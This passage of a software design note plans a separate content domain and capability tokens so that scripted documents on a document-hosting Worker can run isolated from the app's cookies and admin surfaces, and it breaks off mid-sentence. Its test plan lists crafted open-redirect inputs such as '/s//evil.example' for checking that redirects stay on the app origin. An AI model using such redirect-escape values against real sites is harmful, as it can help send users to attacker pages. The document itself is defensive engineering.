# Separate content domain (+ scripted documents) — design note

**Status:** **deferred — post-V1 (refreshed 2026-12 for pickup).** Not built yet;
this is the plan of record for when it ships. The motivating feature is
**scripted (JS) documents**, and the separate content domain is the security
prerequisite for them (§1). Within the Interoperable Context initiative,
scripted documents close the gap against the labs' native artifact and site
features.

The whole matter — domain split *and* JS support — ships as one coherent
capability: the split buys nothing a user notices until scripts turn on, though
it can be landed incrementally behind the `CONTENT_ORIGIN` /
`ALLOW_DOCUMENT_SCRIPTS` config ladder (§5). Two constraints are **locked** and
shape the whole design:

1. **Single-domain must stay a supported deployment.** A deployer who wants one
   origin changes nothing; two-domain is opt-in and is *required only* for JS
   (§5). Static-only single-domain is the safe default and stays byte-identical
   to today.
2. **Scripted documents must NOT be forced-public.** Private docs are scriptable
   from day one of this feature. This is the constraint that pulls the
   **content-origin capability token** (§6) into the core design rather than a
   follow-up — without it, the cookie boundary would make "private + scripted"
   impossible and JS would be a public-only tier, which we explicitly reject.
   *(Whether to relax or stage this constraint for v1 is flagged under open
   decisions below.)*

This note follows the shape of [`vector-search-design.md`](vector-search-design.md):
problem → decisions → mechanics → threat model → deferred. It builds on the
three-plane reframing in **GitHub issue #26** and promotes the "single separate
content domain … the planned next layer" already named in
[`agent-knowledge-host-spec-SOLO-v1.md`](agent-knowledge-host-spec-SOLO-v1.md) §5.

Throughout, the worked example uses `slopcafe.com` as the **app origin** and the
registered `slopcafe.tech` as the **content origin**.

---

## Status 2026-12

Audited against `main` (`99b87e2`, 21 migrations, sanitizer `ammonia-v1.8`) as
Kyle picks this back up with the newly registered `slopcafe.tech` content
origin.

### What is still accurate

- **One Worker, two custom domains** — origin isolation comes from the browser
  hostname (`slopcafe.tech` ≠ `slopcafe.com`), sharing D1 (`META`) and R2
  (`DOCS`) (§4).
- **`.tech` fits all domain/DNS/cookie assumptions** — `.tech` is an ICANN gTLD
  on the Public Suffix List, so `slopcafe.tech` and `slopcafe.com` are distinct
  registrable domains (cross-site; host-only `SameSite=Lax` cookies cannot
  cross), and flat apex hosting works via Cloudflare Custom Domains with no
  wildcard DNS or per-doc subdomains (§10–§11).
- **Config ladder & capability token** — `CONTENT_ORIGIN` unset keeps
  single-domain mode byte-identical; `ALLOW_DOCUMENT_SCRIPTS` stays inert
  without `CONTENT_ORIGIN`; short-lived HMAC tokens (`HMAC_PEPPER` +
  `CAP_EPOCH`) authorize reads on `slopcafe.tech` after D1 revoke checks (§5–§6).
- **Plane-2-only scope** — only browser-framed `/raw` bytes move to
  `slopcafe.tech`; plane 1 (API/MCP) and plane 3/4 (chrome/auth/console) stay
  on `slopcafe.com` (§2).

### What had drifted

- **Domain & `.tech` TLS:** replaced the placeholder domain with `slopcafe.tech`
  throughout; `.tech` is not HSTS-preloaded, so **Always Use HTTPS** and HSTS
  with `preload` eligibility should be enabled on the `slopcafe.tech` Cloudflare
  zone independently (§11).
- **Worker wrapper stack (`src/index.ts`):** now
  `withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))))`. Hostname
  dispatch must sit **outside `wrapWithOAuth` and `withCors`** (sharing
  `withHeadSupport`) so `slopcafe.tech` never serves `/mcp`, `/token`,
  `/register`, `/.well-known/oauth-*`, or CORS preflights — and in two-domain
  mode must **exact-match** `APP_ORIGIN` and `CONTENT_ORIGIN` hosts, returning
  opaque `404` for every other host including `*.workers.dev` and preview URLs
  (§4, §11).
- **Module layout (#72):** `src/serve.ts` split into `src/serve-policy.ts`,
  `src/serve-shell.ts`, `src/serve.ts`, and `src/serve-retired-slug.ts`, plus
  `src/served-version.ts` (#43); `wrangler.toml` is gitignored
  (`wrangler.toml.example` is tracked and ships `workers_dev = true`); MCP split
  into `src/mcp.ts`, `src/mcp-apps.ts`, `src/mcp-toolset.ts`,
  `src/mcp-tools/*.ts`, and `src/mcp-app-template.html` (§12).
- **Sandbox & CSP (`src/serve-policy.ts`):** `SANDBOX` is now
  `"allow-popups allow-popups-to-escape-sandbox"` (safe only while
  `allow-scripts` is off); `SHELL_CSP` already sets `script-src 'self'`
  (`/shell.js`) and `frame-src 'self'`; `RAW_CSP` gained `<style>` support
  (v1.4), inherits `connect-src 'none'` from `default-src 'none'`, must emit a
  CSP `sandbox` directive on **every** content-origin `/raw` response (so direct
  top-level navigation to `slopcafe.tech` stays opaque-origin), and on scripted
  versions adds explicit `script-src`, `connect-src 'none'`, `webrtc 'block'`
  where supported, drops `'self'` from `img-src`/`font-src`, and uses
  `sandbox allow-scripts` only (no popups in v1), paired with
  `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (§8–§9).
- **Per-version script profile:** because `H` is sanitized at write time per
  version (`src/document-write.ts`), `published_ver` and `current_ver` can
  differ, and both `POST /admin/restore` (`src/backup.ts`) and the identical-write
  no-op collapse key on the write-time sanitize step, the script profile belongs
  on `versions` (like `source_format`), not `documents`, with its own
  `sanitizer_v` stamp and included in the no-op collapse key (§9–§10).
- **Routes, #43 pinning & relative links:** four shells embed `/raw` (`/` via
  `HOMEPAGE_PUBLIC_ID`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`), while bundled
  `/docs/*` (`src/platform-docs.ts`) stays static on `slopcafe.com`; public
  `/raw` serves `published_ver` (`SERVED_VER_SQL`); `/d/:id/v/:n/raw` is
  operator-only for *both* public and private docs (so tokens need `"live" |
  "version"` scope); and sanitizer v1.6/v1.7 relative `/d/`, `/s/`, `/docs/`
  links require syntactic `302` redirects on `slopcafe.tech` → `APP_ORIGIN` for
  `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending in `/raw`
  (§4, §6–§7).
- **Bearer/CORS, MCP Apps, backup & search:** app-origin Bearer API reads
  (including `CORS_ALLOWED_ORIGINS` web clients) stay on `slopcafe.com` while
  blocking uncredentialed/cookie browser `/raw` renders (§3, §10); MCP Apps
  (`docs/design/mcp-apps-design.md`, `view_document`) relies on script-free `H`
  for its shadow-root fallback (`on*=` handlers execute via `innerHTML`) and
  needs its guardrail in PR 3 before any door can write scripted versions (§10);
  `markdown.rs` already strips `<script>` subtrees; `src/backup.ts` (#9),
  `src/advisories.ts`, and `src/audit.ts` (#62) need per-version script profile
  support (§10, §12).

### Open decisions for Kyle

1. **JS & interactive HTML scope:** inline `<script>` only (`script-src
   'unsafe-inline'`) vs `<script type="module">` / CDN imports /
   `wasm-unsafe-eval`? Admit `<button>`, `<input>`, `<select>`, `<textarea>`,
   `<canvas>`, `<dialog>` alongside `<script>`? **Recommendation:** keep
   `on*=` attributes stripped (require `<script>` + `addEventListener`), which
   also defends `#doc-fallback`'s `innerHTML` path (§10).
2. **Network & popup policy:** keep `connect-src 'none'` (blocks
   `fetch`/XHR/`WebSocket`/`EventSource`/`sendBeacon`, plus `webrtc 'block'`
   where supported and `'self'` dropped from `img-src`/`font-src` on scripted
   versions — not "zero exfiltration"; see residual channels in §13) vs host
   allowlist vs `connect-src https:`? **Recommendation for popups in v1:**
   scripted frames get **`sandbox="allow-scripts"` only** (dropping
   `allow-popups` and `allow-popups-to-escape-sandbox`), paired with CSP
   `sandbox allow-scripts`, a visible "Scripted document" marker in the shell
   chrome, and `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML
   (§8–§9).
3. **Public vs private & opt-in authority:** enable scripted docs for both
   private and public documents from day one (locked constraint #2) or stage
   private-only first? **Recommendation for v1 opt-in authority:**
   **operator-only** (like `visibility`/`promote`), rather than agent-declarable
   on private docs (can be relaxed later if desired).
4. **Per-version vs per-document script profile:** **Recommendation:** store the
   script profile **per version** on `versions` (like `source_format`), derive
   sandbox/CSP from the served version's profile, include it in the
   identical-write collapse key, and treat changing it as a content write (§9)
   — rather than a mutable document-level flag.
5. **Top-level access to content-origin `/raw`:** every content-origin `/raw`
   response **requires** a CSP `sandbox` directive regardless (so direct
   top-level navigation still runs in an opaque origin, §8). Open choice: keep
   tokenless public `/raw` directly navigable (sandboxed) on `slopcafe.tech`, or
   also return opaque `404` when `Sec-Fetch-Dest` is present and not `iframe`
   (making the app-origin shell the sole browser entry point).
6. **JS-generated content in `/text`, search, Vectorize & packs:** scripted
   versions whose visible body is constructed by JS will yield empty/sparse text
   from `htmlToMarkdown` (`/text`, FTS5, Vectorize embeddings, context packs).
   Accept that (with authoring guidance to include static semantic markup /
   title / description), or require a non-empty static fallback body?
7. **Static docs at rung 2 vs scripted-only split:** move **all** browser-framed
   `/raw` bytes (static + scripted) to `slopcafe.tech` at rung 2 (recommended:
   uniform origin boundary, single framing path, app-origin `/raw` becomes
   Bearer-only; de-risk PR 2 by shipping with `CONTENT_ORIGIN` unset first), or
   move only scripted versions to `slopcafe.tech` (smaller PR 2 blast radius, at
   the cost of dual framing paths and keeping cookie-authenticated `/raw` on
   `slopcafe.com`).
8. **MCP Apps (`view_document`) handling:** degrade scripted versions to a
   metadata card ("Open on the web") or serve a static-sanitized fallback
   preview (never injecting script-bearing HTML into `#doc-fallback`)?
9. **Relative on-platform links on `slopcafe.tech`:** confirm syntactic `302`
   redirects for `/s/*`, `/docs` / `/docs/*`, and any `/d/*` path not ending in
   `/raw` → `APP_ORIGIN` (recommended; keeps R2 bytes origin-agnostic while
   preserving `/d/<id>/v/<n>`, `/manage`, and `/text` links).
10. **Unknown-host policy & `slopcafe.tech` zone controls:** confirm exact-host
    matching with opaque `404` for any host other than `APP_ORIGIN` or
    `CONTENT_ORIGIN` (`workers_dev = false` and `preview_urls = false`), and
    decide what Cloudflare WAF / rate-limiting rules to provision on the new
    `slopcafe.tech` zone (§11).

### Proposed implementation plan (PR-sized slices)

1. **PR 1 — Config readers & pure capability-token core** (`src/content-origin.ts`,
   `src/content-cap.ts`, `src/env.ts`, `wrangler.toml.example`): fail-safe
   config ladder helpers + pure scoped `mintContentCap` / `verifyContentCap`
   (`pv: 1`, `s: "live" | "version"`, `HMAC_PEPPER` + `CAP_EPOCH`, fail-closed
   if pepper unset).
   *Tests:* `test/content-cap.test.mjs` (round-trip, expiry, tamper, scope/doc/
   version mismatch, epoch/pepper rotation, empty pepper, config ladder).
2. **PR 2 — Outermost hostname dispatch & two-domain static serving**
   (`src/index.ts`, `src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`):
   `withContentOrigin` outside `wrapWithOAuth` + `withCors` (with
   `withHeadSupport`), exact-matching `APP_ORIGIN` host and `CONTENT_ORIGIN`
   host with opaque `404` for every other host (including `*.workers.dev` and
   preview URLs); content routes with CSP `sandbox` directive on every
   content-origin `/raw` response + syntactic `302` link redirects (`/s/*`,
   `/docs`, `/docs/*`, and `/d/*` not ending in `/raw`, origin-validated) +
   opaque `404` catch-all; all four shells wired to `CONTENT_ORIGIN` + dynamic
   CSP; app-origin `/raw` restricted to Bearer-only in two-domain mode; `/healthz`
   status block.
   *Rollout note:* PR 2 is the highest-risk slice (it re-routes all traffic and
   makes app-origin `/raw` Bearer-only in two-domain mode). **Ship PR 2 with
   `CONTENT_ORIGIN` unset in production first** to prove zero regression in
   single-domain pass-through mode, then enable `CONTENT_ORIGIN` on staging
   before production.
   *Tests:* unit tests for CSP builders (including CSP `sandbox` directive),
   exact-host dispatch isolation (content host never emits `Set-Cookie` and
   ignores `Cookie`/`Authorization`; `/mcp`, `/register`, `/token`,
   `/authorize`, `/login`, `/admin/*`, `/openapi.json`, `/healthz`,
   `/.well-known/*`, and `OPTIONS` all `404` on content host; unknown hosts
   including `*.workers.dev` and preview URLs `404`; `Host` case, default/custom
   port, and trailing-dot variants), and redirect safety (targets cannot leave
   `APP_ORIGIN`: `/s//evil.example`, `/d//evil.example`, backslashes; `/d/<id>/v/<n>`,
   `/manage`, `/text` redirect while `/d/*/raw` does not);
   `test/e2e/content-domain.sh` (single-domain byte-identity, public/private/
   historical renders, `#43` `published_ver` pinning, instant revoke kill,
   opaque `404` parity, `If-None-Match` `304` after gate, browser test proving
   top-level navigation to content-origin `/raw` runs in an opaque origin
   `window.origin === "null"`).
3. **PR 3 — Schema, scripted sanitizer profile, `view_document` guardrail, advisories & backup/restore**
   (`migrations/0022_…sql`, `sanitizer/src/lib.rs`, `src/sanitizer.ts`,
   `src/advisories.ts`, `src/document-write.ts`, `src/backup.ts`,
   `src/contract.ts`, `src/audit.ts`, `src/mcp-tools/view-document.ts`,
   `src/mcp-app-template.html`, `openapi.json`): per-version script profile on
   `versions` (`versions.script_profile`, CHECK-pinned `'static' | 'scripted'`,
   default `'static'`), separate `sanitize_scripted` profile with its **own**
   version stamp (e.g., `ammonia-scripted-v1.0` — keeping static `sanitize()`
   and static `sanitizer_version()` byte-identical so static re-pushes do not
   mint spurious versions), profile included in `updateDocumentCore`'s
   identical-write collapse key, `view_document` guardrail keeping
   script-bearing `H` out of `#doc-fallback` (landed **before** any scripted
   writes are reachable), advisories, per-version backup/restore preservation,
   contract/OpenAPI, and audit event. **No HTTP, MCP, or admin door can select
   the scripted profile until PR 4.**
   *Tests:* `cargo test` + `bypass_corpus.rs` (static unchanged, scripted
   allowlist enforced, `markdown.rs` drops `<script>`), `test/advisories.test.mjs`,
   `test/contract.test.mjs`, `test/backup-format.test.mjs`, `test/audit.test.mjs`,
   `test/openapi.test.mjs`, `test/mcp-errors.test.mjs` (`view_document`
   guardrail), and no-op collapse test (profile change writes a new version;
   identical static re-push still collapses).
4. **PR 4 — Scripted render gate, CSP/sandbox activation & opt-in write doors**
   (`src/serve-policy.ts`, `src/serve-shell.ts`, `src/serve.ts`,
   `src/admin-documents.ts`, `src/manage.ts`, `src/login.ts`, `src/authorize.ts`,
   `src/console.ts`, `src/mcp-tools/*`): rung-3 scripted `RAW_CSP` (explicit
   `script-src`, explicit `connect-src 'none'`, `webrtc 'block'` where
   supported, `img-src data:`, `font-src data:`, CSP `sandbox allow-scripts`) +
   iframe `SANDBOX` (`"allow-scripts"` only in v1) derived from the **served
   version's** profile; visible "Scripted document" marker in shell chrome;
   `Cross-Origin-Opener-Policy: same-origin` on app-origin HTML (`/login`,
   `/authorize`, `/admin/console/*`, `/d/:id/manage`, shells); and opt-in write
   controls per decision #3.
   *Tests:* `test/e2e/scripted-docs.sh` (rung-3 refusal in single-domain mode,
   static versions unchanged in two-domain mode, scripted headers + CSP
   `sandbox allow-scripts` + iframe `sandbox="allow-scripts"`, top-level `/raw`
   browser test verifying opaque origin `null`, mixed-profile `published_ver` vs
   `current_ver` and `/v/:n` rendering, shell "Scripted document" badge, COOP on
   app-origin HTML, `view_document` safe degradation), plus manual staging
   verification on `slopcafe.com` + `slopcafe.tech` with Always Use HTTPS and
   HSTS preload readiness enabled on `slopcafe.tech`.
5. **PR 5 — Docs, runbooks & status flip** (`docs/security-model.md`,
   `docs/http-api.md`, `docs/cloudflare-setup.md`, `docs/agent-setup-runbook.md`,
   `docs/feature-roadmap.md`, `skills/publishing.md`, SOLO spec §5/§7,
   `CLAUDE.md`, `README.md`, this note, `npm run build:docs`).
   *Tests:* `npm run typecheck && npm test` (`test:docs-bundle`, `test:openapi`,
   `test:lockstep`) and `npm run test:e2e`.

---

## 1. Problem & goal

Documents render today under `<iframe sandbox="allow-popups
allow-popups-to-escape-sandbox">` (`SANDBOX` in `src/serve-policy.ts`) with
**no** `allow-scripts` and **no** `allow-same-origin`, behind a strict CSP
(`RAW_CSP` in `src/serve-policy.ts`). *(Note: since the original draft, `SANDBOX`
gained `allow-popups allow-popups-to-escape-sandbox` so clicked `target="_blank"`
links open tabs — safe because script execution stays off; see §9.)* That static
tier is safe *same-origin* only because there is no script: the sandbox gives
the frame an opaque origin, so even though the bytes come from `slopcafe.com`,
there is no script to reach `slopcafe.com`'s cookies, session, or DOM.

The moment we want **scripted documents** (issue #3, "Consider supporting
JavaScript"), same-origin stops being safe. A doc with `allow-scripts` served
from `slopcafe.com` could script the app origin if the sandbox were ever
misconfigured or navigated directly at `/d/:id/raw` — reading the operator
session cookie surface, calling same-origin admin endpoints, or scraping CSRF
nonces from `/admin/console/*`. CSP narrows this, but the **origin** is the real
boundary, and same-origin throws it away.

The fix is the long-named **separate content domain**: serve document bytes from
a *different registrable domain* (`slopcafe.tech`) so a scripted doc runs on an
origin with **no relationship** to the app — no app cookies, no app DOM, and
(under `default-src 'none'` / `connect-src 'none'` / `webrtc 'block'` where
supported) no `fetch`/XHR/`WebSocket` network back (with residual channels
documented in §13). Then `allow-scripts` grants the doc interactivity over *its
own* inert DOM and nothing else.

**Goal:** make scripted documents possible *without* forcing them public,
*without* breaking single-domain deployments, *without* weakening the
publication boundary (issue #43) or MCP Apps safety, and *without* moving the
load-bearing CSP/sanitize wall (plane 2 in §2) somewhere a deployer can replace
it.

## 2. Scope — which plane moves (and which must not)

From issue #26's taxonomy, the codebase has three planes. This feature touches
exactly one of them, and the discipline is in **not** touching the others:

- **Plane 1 — control/data plane** (`/mcp`, `/admin/*` JSON, write/read/search/
  pack APIs, `/openapi.json`, `/healthz`, `/.well-known/*`). Stays wholly on the
  app origin (`slopcafe.com`). Untouched.
- **Plane 2 — render wall** (`/raw` bytes + CSP + sanitize). *Its browser-framed
  bytes* relocate to the content origin (`slopcafe.tech`). It stays
  **authoritative and non-optional** — this is not "frontend a deployer can
  swap," it is security infrastructure that now lives on a second origin. The
  *shells* (the outer chrome at `/`, `/d/:id`, `/s/:slug`, `/d/:id/v/:n`) stay
  on the app origin and point *at* the content origin. Bundled platform
  documentation (`/docs`, `/docs/:name`, `/docs/:name/raw` in
  `src/platform-docs.ts`) is build-time static Markdown with no user scripting
  and stays on the app origin.
- **Plane 3 / plane-4 chrome** (consent `/authorize`, `/login`, `/logout`,
  `/admin/console/*`, `/d/:id/manage`, `/shell.js`, homepage branding). Stays on
  the app origin. Untouched.

The single most important non-goal: **the content origin must never become a
swappable/forkable surface.** It is the same authoritative Worker code, reached
via a second hostname. Issue #26's "let people roll a custom frontend" applies
to plane 4 only — never to plane 2's byte path.

## 3. Decisions (locked for when this ships)

1. **One Worker, two custom domains** — not two Workers (§4). Origin isolation
   comes from the *hostname the browser sees*, not from separate compute.
2. **`CONTENT_ORIGIN` is the master switch.** Unset → single-domain, static-only,
   byte-identical to today. Set → two-domain, JS-eligible (§5).
3. **In two-domain mode, the app origin emits NO browser-rendered document bytes.**
   The content origin (`slopcafe.tech`) becomes the *sole* browser iframe byte
   surface for both public and private docs (and historical versions). On
   `slopcafe.com`, uncredentialed and cookie-authenticated requests to
   `/d/:id/raw` and `/d/:id/v/:n/raw` return opaque `404` so a browser can never
   navigate directly to executable document HTML on the app origin. Programmatic
   **Bearer-authenticated** byte/API surfaces (`/text`, `/source`, `/links`,
   MCP, and `Authorization: Bearer` reads of `/d/:id`, `/s/:slug`, `/d/:id/raw`,
   `/d/:id/v/:n/raw` used by headless scripts and `CORS_ALLOWED_ORIGINS` web
   clients) stay on the app origin — Bearer headers are never ambient in a
   browser navigation, and those responses keep non-executable headers (never
   relaxing `RAW_CSP` on `slopcafe.com`).
4. **Private docs and historical versions render on the content origin via a
   short-lived capability token** minted by the app-origin shell after its
   authorization check passes (§6). This keeps "private + scripted" possible
   across the cookie boundary and preserves operator-only historical versions
   even for public documents.
5. **`allow-scripts` is per-version opt-in**, never `allow-same-origin`, and no
   popups in v1 (§9). The script profile lives on `versions` (like
   `source_format`), sandbox and `RAW_CSP` are derived from the **served
   version's** profile, and every content-origin `/raw` response also sends a
   CSP `sandbox` directive so direct top-level navigation cannot escape the
   opaque origin (§8–§9). Static versions keep the static sandbox and scriptless
   `RAW_CSP` even in two-domain mode.
6. **The token substitutes for the principal/visibility check only** — never for
   the existence/revoked gate or the publication boundary, which the content
   branch still enforces against D1 (§6, §13). A leaked token cannot outlive a
   revoke, and a live-doc token cannot reach an unpromoted version.

## 4. Topology — one Worker, two custom domains

A Cloudflare Worker can bind to multiple custom domains. Bind the same Worker to
both `slopcafe.com` and `slopcafe.tech`.

**Wrapper-stack placement (corrected from the original note):** `src/index.ts`
now exports a four-wrapper stack around `innerHandler`:

```ts
export default withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler))));
```

Because `wrapWithOAuth` (`@cloudflare/workers-oauth-provider`) intercepts
`/mcp`, `/token`, `/register`, `/.well-known/oauth-authorization-server`, and
`/.well-known/oauth-protected-resource` **before** `innerHandler` ever runs —
and `withCors` answers `OPTIONS` preflights inside it — hostname dispatch
**cannot** live inside `innerHandler`. Placing it there would leave
`slopcafe.tech` serving OAuth discovery, DCR registration, token exchange, MCP,
and CORS headers.

Instead, content-origin dispatch sits **outside `wrapWithOAuth` and `withCors`**
(e.g., `withContentOrigin(withAudit(wrapWithOAuth(withCors(withHeadSupport(innerHandler)))))`),
with `withHeadSupport` also wrapping the content branch so `HEAD /d/:id/raw`
continues to work. In two-domain mode, `withContentOrigin` **fails closed on
unknown hosts**: it exact-matches the normalized `APP_ORIGIN` host for the app
stack, exact-matches the normalized `CONTENT_ORIGIN` host for `contentHandler`,
and returns an **opaque `404`** for any other `Host` (including
`*.workers.dev`, preview URLs, stray CNAMEs, or unredirected aliases):

```
   slopcafe.com  ───────► ┌─ one Worker, one set of bindings ──────────────────┐
   (app origin)           │  withContentOrigin (outermost, exact host match)   │
                          │    host == APP_ORIGIN host                         │
                          │      → withAudit → wrapWithOAuth → withCors →      │
                          │        withHeadSupport → innerHandler              │
                          │        (planes 1, 3, 4 + plane-2 shells pointing   │
                          │         at slopcafe.tech + Bearer-only API reads)  │
                          │                                                    │
   slopcafe.tech ───────► │    host == CONTENT_ORIGIN host                     │
   (content origin)       │      → withHeadSupport → contentHandler            │
                          │        ONLY:                                       │
                          │          GET/HEAD /d/:id/raw                       │
                          │          GET/HEAD /d/:id/v/:n/raw                  │
                          │          GET /s/*, /docs, /docs/*,                 │
                          │              /d/* (not ending in /raw) → 302 APP   │
                          │        anonymous, no cookies, no OAuth, no CORS,   │
                          │        CSP sandbox on every /raw,                  │
                          │        opaque 404 for everything else              │
                          │                                                    │
   other Host    ───────► │    anything else (*.workers.dev, preview URLs, …)  │
                          │      → opaque 404 (fail closed)                    │
                          └────────────────────────────────────────────────────┘
                                      │                    │
                                 D1 (META)             R2 (DOCS)
```

*(When `CONTENT_ORIGIN` is unset, `withContentOrigin` is a zero-cost pass-through
to the existing stack. In two-domain mode, host matching normalizes case and
default port via `URL.host`, rejecting trailing-dot or unknown hosts with the
same opaque `404`.)*

**Why syntactic redirects on `slopcafe.tech` for `/s/*`, `/docs*`, and non-`/raw` `/d/*`:**
Sanitizer v1.6/v1.7 injects `target="_blank" rel="noopener noreferrer"` on
relative on-platform links (`href="/s/…"`, `href="/d/…"`, `href="/docs…"`).
When document bytes are served from `https://slopcafe.tech/d/:id/raw`, the
browser resolves those relative hrefs against `https://slopcafe.tech`. Without
routing them back to `APP_ORIGIN`, every cross-document link in the corpus
would 404 — including links to `/d/<id>/v/<n>`, `/d/<id>/manage`, and
`/d/<id>/text`, not just bare `/d/<id>`. A purely syntactic `302` redirect on
`slopcafe.tech` for `/s/<rest>`, `/docs` / `/docs/<rest>`, and **any `/d/*`
path not ending in `/raw` (or `/raw/`)** → `${APP_ORIGIN}${pathname}${search}`
touches no DB, creates no existence oracle, preserves `Referrer-Policy:
no-referrer`, and keeps stored R2 bytes completely origin-agnostic (preserving
single-domain mode and backup portability). Path validation must ensure the
resolved `Location` target can never leave `APP_ORIGIN` (rejecting leading
`//`, backslashes `\`, or any URL whose `.origin !== APP_ORIGIN` with opaque
`404`). In-frame, the shell's `frame-src https://slopcafe.tech` blocks the
`302` from loading `slopcafe.com` inside the iframe, while clicked
`target="_blank"` anchors on static docs open normally in a new tab on
`slopcafe.com`.

**Why one Worker, not two.** Serving a `/raw` requires a D1 lookup (resolve
`public_id` → `revoked_at` / `visibility` / `published_ver` / `current_ver` →
R2 key + `source_format` + per-version script profile) and an R2 GET. A "thin proxy" content Worker would
still need both bindings — it is not thin. A second Worker buys *code*
blast-radius isolation (a minimal content codebase an admin/MCP bug can't reach)
but **zero** extra *origin* isolation — that is already won by the second
hostname. Start with one Worker; revisit only if the threat model later demands
code isolation. The two-Worker variant, if ever taken, shares this note's seams
verbatim — only the deploy unit changes.

## 5. Configuration — the switch and the ladder

Four `[vars]`, following the `DEFAULT_DOCUMENT_VISIBILITY` / `SESSION_EPOCH` /
`CORS_ALLOWED_ORIGINS` / `HOMEPAGE_PUBLIC_ID` single-reader discipline
(non-secret config in gitignored `wrangler.toml`, documented in tracked
`wrangler.toml.example`, declared in `src/env.ts`, and read exclusively through
normalizing helpers in `src/content-origin.ts`):

```toml
[vars]
APP_ORIGIN             = "https://slopcafe.com"   # exact app origin for frame-ancestors & link redirects
CONTENT_ORIGIN         = "https://slopcafe.tech"  # UNSET = single-domain mode (master switch)
ALLOW_DOCUMENT_SCRIPTS = "false"                  # JS opt-in; only honorable when CONTENT_ORIGIN is set
CAP_EPOCH              = "1"                      # rotation counter for content capability tokens (default "1")
```

Origins are parsed through the same strict canonicalization rules as
`normalizeOrigin` in `src/cors.ts` (scheme + host + optional port; no path,
query, fragment, userinfo, or wildcard). In addition:

- `CONTENT_ORIGIN` and `APP_ORIGIN` must be **distinct origins** (and for
  production non-loopback hosts, distinct registrable domains over `https:`). If
  `CONTENT_ORIGIN` is set without a valid `APP_ORIGIN`, or matches `APP_ORIGIN`,
  fail closed and log (same discipline as `cors.bad_origin` /
  `HOMEPAGE_PUBLIC_ID`).
- Never allow `http:` for non-loopback `CONTENT_ORIGIN` or `APP_ORIGIN` (plain
  `http://localhost:…` / `http://127.0.0.1:…` stays permitted for `wrangler dev`).

The config **ladder** — each rung gated on the one below, so misconfiguration
fails safe:

1. **`CONTENT_ORIGIN` unset → single-domain, static-only.** Byte-serving is
   same-origin `/d/:id/raw`, shell CSP `frame-src 'self'`, raw CSP
   `frame-ancestors 'self'`, scripts off. Unchanged from today.
   `ALLOW_DOCUMENT_SCRIPTS` is **inert** here — a single-domain deploy *cannot*
   enable scripts (there is no isolated origin to run them on), and the code
   must refuse to honor it.
2. **`CONTENT_ORIGIN` set (with valid, distinct `APP_ORIGIN`) → two-domain,
   isolated rendering.** All browser-framed doc bytes serve from `slopcafe.tech`;
   private docs and historical versions carry a capability token. Still static
   unless rung 3.
3. **`ALLOW_DOCUMENT_SCRIPTS=true` (requires rung 2) → scripts eligible.**
   The served version's per-version script profile (`versions.script_profile`)
   then decides which versions actually get `allow-scripts` and the scripted
   `RAW_CSP` (§8–§9).

`APP_ORIGIN` is explicit (not derived from the request) because the content
branch must name it *exactly* in `frame-ancestors` (§8) and in syntactic
redirects (§4), while the content request's own `Host` is `slopcafe.tech`, not
`slopcafe.com`.

## 6. The content-origin capability token (the private & history bridge)

This is the mechanism that makes constraint #2 (no forced-public) and operator
version-history viewing hold across the domain split. `slopcafe.tech` is a
different registrable domain from `slopcafe.com`, so the operator's host-only
`SameSite=Lax` `awh_session` cookie **structurally cannot reach it** — the
content origin's principal is *always anonymous by construction*. For live
public docs that is exactly right. For **private docs** and for **operator
historical-version views** (`/d/:id/v/:n/raw`, which `src/serve.ts` gates as
operator-only for *both* public and private documents), we need to authorize a
read without the cookie following. A **short-lived signed capability token**
does it.

**Minted** by the app-origin **shell** handlers (`serveShell` / `serveBySlug`
for private live docs after `canRead` passes; `serveVersionShell` for *every*
historical version — public or private — after `authenticateOperatorRequest`
passes):

```
payload = base64url(JSON{ pv: 1, s: "live" | "version", d: public_id, v: version_no, exp: nowMs + TTL })
token   = payload + "." + hmacSha256Hex(payload, capSigningKey)
```

- **Pure crypto core (`src/content-cap.ts`)** following `src/session.ts`'s exact
  discipline: reuses `hmacSha256Hex` and `timingSafeEqual` from `src/auth.ts`,
  takes explicit `nowMs` / `pepper` / `epoch`, checks the signature **before**
  `JSON.parse`, validates `pv === 1` and finite `exp > nowMs`, and **fails
  closed** (refuses to mint / returns `null` on verify) if `HMAC_PEPPER` is
  unset or empty.
- **`capSigningKey`** derives from `HMAC_PEPPER`, **not** `OPERATOR_TOKEN`:
  `hmacSha256Hex("awh-content-cap/v" + CAP_EPOCH, HMAC_PEPPER)`. The token is a
  doc-read grant available to any `canRead`-passing principal (or an operator
  shell), not the operator *principal*, so it must not ride the session-rotation
  key. `CAP_EPOCH` (default `"1"`) is the cheap "invalidate all outstanding
  caps" knob; rotating `HMAC_PEPPER` also invalidates them. Same Worker serves
  both origins, so the key is in scope on the content branch with no extra
  plumbing. Never log the token in application logs or `audit_events` (same
  discipline as OAuth tokens / minted keys / session signing keys). *(Note:
  Cloudflare Workers Logs (`[observability]`) automatically record request URLs
  including `?t=` query strings inside the operator's account — see §13.)*
- **TTL** short (~5 min). The iframe loads once on shell render, so a short life
  is ample; a stale token just means reloading the top-level shell, which
  re-mints. Bounds the capability-URL exposure window (§13).
- **Explicit scope (`s`) + doc + version (`d`, `v`).** Separating `"live"` from
  `"version"` guarantees a live-doc token cannot be replayed against
  `/d/:id/v/:n/raw` and a historical-version token cannot be replayed against
  `/d/:id/raw`.

**Verified** on the content branch, in strict no-oracle order:

- **`GET /d/:id/raw` (live document):**
  1. Validate `PUBLIC_ID_RE` and run the D1 lookup using `SERVED_VER_SQL`
     (`src/served-version.ts`, issue #43). Missing row or `revoked_at` set →
     opaque `404`. *(The token never bypasses this — revoke kills a leaked token
     instantly.)*
  2. `visibility === "public"` → serve the promoted `published_ver` bytes
     resolved by `SERVED_VER_SQL`, **no token required** (any `?t=` is ignored,
     so a token can never override the publication boundary on a public doc;
     every response still carries a CSP `sandbox` directive so direct top-level
     navigation runs in an opaque origin — see §8 and open decision #5 on
     optional `Sec-Fetch-Dest` gating).
  3. `visibility === "private"` → require `?t=`. Constant-time-verify the HMAC,
     check `pv === 1`, `s === "live"`, `exp > now`, and `d === public_id`, then
     look up and serve **exact** version `v` (`version_no = v` on `d` with
     `d.revoked_at IS NULL`); return the same opaque `404` if that version row
     is absent or the document is revoked. Any failure → the **same opaque
